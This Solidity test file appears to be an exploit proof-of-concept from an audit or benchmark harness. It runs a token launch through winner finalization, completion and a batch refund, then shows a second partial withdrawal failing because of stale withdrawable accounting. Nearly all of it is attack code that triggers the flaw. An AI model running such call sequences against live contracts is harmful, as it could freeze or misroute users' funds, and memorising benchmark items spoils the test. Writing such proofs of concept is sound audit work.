// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_455_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        bytes32[] memory ids = new bytes32[](2);
        ids[0] = keccak256("p1");
        ids[1] = keccak256("p2");
        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;
        _setupParticipations(ids, users);

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = ids[0];
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        bytes32[] memory refunds = new bytes32[](1);
        refunds[0] = ids[1];
        vm.prank(operator);
        launch.batchRefund(testLaunchGroupId, refunds);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));

        // Partial withdraw first
        vm.prank(testWithdrawalAddress);
        launch.withdraw(address(currency), withdrawable / 2);

        // Second withdraw for remaining stale withdrawable amount
        uint256 remaining = launch.getWithdrawableAmountByCurrency(address(currency));
        vm.prank(testWithdrawalAddress);
        bool ok = true;
        try launch.withdraw(address(currency), remaining) {
            ok = true;
        } catch {
            ok = false;
        }
        assertFalse(ok, "second withdraw should fail due to stale accounting");
    }
}
